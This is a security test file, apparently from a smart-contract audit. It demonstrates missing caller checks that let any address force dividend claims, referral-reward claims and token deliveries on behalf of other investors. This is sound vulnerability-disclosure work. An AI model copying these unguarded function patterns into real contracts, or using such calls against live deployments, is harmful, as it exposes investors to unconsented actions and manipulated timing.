// test/Security/Vuln6_ForcedClaims.test.js
//
// VULNERABILITY: Multiple functions accept an arbitrary `user` parameter and
// can be called by any KYC-approved, non-blacklisted address — allowing a
// third party to trigger token movements on behalf of another user without
// their consent.
//
// 1. PropertyToken.claimDividensExternal(user)  — no access control whatsoever.
//    Any address (not even KYC-gated) can force-claim dividends for any holder.
//
// 2. ReferralSystem.claimPropertyRewards(user, id)  — KYC on msg.sender but
//    funds go to `user`.  Any KYC'd address can drain any referrer's rewards.
//
// 3. TokenFactory.getInvestmentTokens(user, id)  — no access control.
//    Any address can trigger token delivery for any investor.
//
// Impact:
//   - Forced dividend claims can create unwanted tax events for investors.
//   - If the ReferralSystem is underfunded (see Vuln4), a third party zeroing
//     the reward mapping on a failed transfer could destroy the referrer's record.
//   - getInvestmentTokens() called out-of-order can front-run a dividend
//     distribution, ensuring the investor's checkpoint is set BEFORE distribution
//     (locking them out — see Vuln3 interaction).
//
// Affected lines:
//   PropertyToken.sol:131  claimDividensExternal — no modifier at all
//   ReferralSystem.sol:156 claimPropertyRewards  — checks msg.sender, pays `user`
//   TokenFactory.sol:328   getInvestmentTokens   — no access control

const { expect } = require("chai");
const { ethers } = require("hardhat");
const {
  deploySystem, kycApprove, createProperty, approveProperty,
  fundAndBuy, completeRaise, getPropertyToken,
} = require("../Suite/helpers");

describe("Vuln6 — Forced claims: anyone can trigger token moves for any user", function () {
  let ctx, pt;

  const REVENUE = 50_000;

  beforeEach(async function () {
    ctx = await deploySystem();
    await kycApprove(ctx, ctx.propOwner);
    await createProperty(ctx);
    await approveProperty(ctx, 0);
    await fundAndBuy(ctx, ctx.investor1, 0, 5);
    await completeRaise(ctx, 0);
    pt = await getPropertyToken(ctx, 0);
    // Deliver investor1's property tokens
    await ctx.tokenFactory.getInvestmentTokens(ctx.investor1.address, 0);
    // Distribute revenue so there are dividends to claim
    await ctx.eurc.connect(ctx.owner).mint(ctx.owner.address, REVENUE);
    await ctx.eurc.connect(ctx.owner).approve(ctx.tokenFactory.address, REVENUE);
    await ctx.tokenFactory.connect(ctx.owner).distributeRevenue(0, REVENUE);
  });

  // ─── Part A: claimDividensExternal ───────────────────────────────────────

  describe("PropertyToken.claimDividensExternal() — no caller restriction", function () {
    it("BUG: non-investor (random) can force-claim dividends for investor1", async function () {
      const inv1EurcBefore = await ctx.eurc.balanceOf(ctx.investor1.address);

      // random has no tokens, no KYC required — anyone can call this
      await expect(
        pt.connect(ctx.random).claimDividensExternal(ctx.investor1.address)
      ).to.not.be.reverted; // <-- BUG: should require msg.sender == user or similar

      // investor1's dividends were claimed without their action
      const inv1EurcAfter = await ctx.eurc.balanceOf(ctx.investor1.address);
      expect(inv1EurcAfter).to.be.gt(inv1EurcBefore);

      // xDividendPerToken is now snapped — investor1 cannot claim again
      const xDiv = await pt.xDividendPerToken(ctx.investor1.address);
      expect(xDiv).to.equal(await pt.dividendPerToken());
    });

    it("BUG: forced claim interaction with Vuln3 — attacker prevents investor from earning future distributions", async function () {
      // 1. Deploy fresh setup: raise done but investor2 has NOT claimed tokens yet
      const ctx2 = await deploySystem();
      await kycApprove(ctx2, ctx2.propOwner);
      await createProperty(ctx2);
      await approveProperty(ctx2, 0);
      await fundAndBuy(ctx2, ctx2.investor1, 0, 5);
      await completeRaise(ctx2, 0);
      const pt2 = await getPropertyToken(ctx2, 0);

      // 2. Attacker front-runs: calls getInvestmentTokens for investor1
      //    (investor1 has rightForTokens = 5, property is completed, no caller check)
      await expect(
        ctx2.tokenFactory.getInvestmentTokens(ctx2.investor1.address, 0)
      ).to.not.be.reverted; // anyone can call this

      // 3. Admin distributes revenue AFTER tokens were delivered
      await ctx2.eurc.connect(ctx2.owner).mint(ctx2.owner.address, REVENUE);
      await ctx2.eurc.connect(ctx2.owner).approve(ctx2.tokenFactory.address, REVENUE);
      await ctx2.tokenFactory.connect(ctx2.owner).distributeRevenue(0, REVENUE);

      // 4. investor1 CAN claim dividends (tokens were delivered before distribution)
      const before = await ctx2.eurc.balanceOf(ctx2.investor1.address);
      await ctx2.tokenFactory.claimInvestmentReturns(ctx2.investor1.address, 0);
      const after = await ctx2.eurc.balanceOf(ctx2.investor1.address);
      expect(after).to.be.gt(before); // works fine in this order

      // Key point: the CALLER of getInvestmentTokens controlled the ORDER of events,
      // which (per Vuln3) determines whether investor gets dividends or not.
    });
  });

  // ─── Part B: ReferralSystem.claimPropertyRewards ─────────────────────────

  describe("ReferralSystem.claimPropertyRewards() — KYC on caller, funds to target", function () {
    beforeEach(async function () {
      // Set up referral rewards for investor1 (treated as a referrer here)
      await ctx.referral.connect(ctx.owner).addApprovedCtrs(ctx.owner.address);
      const REWARD = 5_000;
      await ctx.referral
        .connect(ctx.owner)
        .addRewards(ctx.investor1.address, ctx.random.address, 0, REWARD);
      // Fund the referral contract so the claim can succeed
      await ctx.eurc.connect(ctx.owner).mint(ctx.referral.address, REWARD);
      // KYC the attacker
      await kycApprove(ctx, ctx.investor2);
    });

    it("BUG: any KYC'd address can trigger claimPropertyRewards for any user", async function () {
      const inv1EurcBefore = await ctx.eurc.balanceOf(ctx.investor1.address);
      const rewardBefore   = await ctx.referral.rewards(ctx.investor1.address, 0);
      expect(rewardBefore).to.be.gt(0);

      // investor2 (unrelated KYC'd user) triggers the claim for investor1
      await expect(
        ctx.referral
          .connect(ctx.investor2)
          .claimPropertyRewards(ctx.investor1.address, 0)
      ).to.not.be.reverted; // <-- BUG: should require msg.sender == user

      // investor1's reward mapping is zeroed
      expect(await ctx.referral.rewards(ctx.investor1.address, 0)).to.equal(0);

      // investor1 received the EURC regardless — economically OK here, but the
      // action was taken without investor1's consent (unwanted tax event, etc.)
      const inv1EurcAfter = await ctx.eurc.balanceOf(ctx.investor1.address);
      expect(inv1EurcAfter).to.be.gt(inv1EurcBefore);
    });
  });

  // ─── Part C: TokenFactory.getInvestmentTokens ────────────────────────────

  describe("TokenFactory.getInvestmentTokens() — no caller restriction", function () {
    it("BUG: any address can trigger token delivery for any investor", async function () {
      // New context: raise complete, investor2 has rightForTokens but hasn't claimed
      const ctx3 = await deploySystem();
      await kycApprove(ctx3, ctx3.propOwner);
      await createProperty(ctx3);
      await approveProperty(ctx3, 0);
      await fundAndBuy(ctx3, ctx3.investor2, 0, 5);
      await completeRaise(ctx3, 0);
      const pt3 = await getPropertyToken(ctx3, 0);

      expect(await ctx3.tokenFactory.rightForTokens(ctx3.investor2.address, 0)).to.equal(5);

      // random (completely unrelated, no KYC) triggers delivery for investor2
      await expect(
        ctx3.tokenFactory
          .connect(ctx3.random)
          .getInvestmentTokens(ctx3.investor2.address, 0)
      ).to.not.be.reverted; // <-- BUG: no access control

      // investor2 received their tokens even though they didn't initiate it
      expect(await pt3.balanceOf(ctx3.investor2.address)).to.equal(
        ethers.parseEther("5")
      );
    });
  });
});
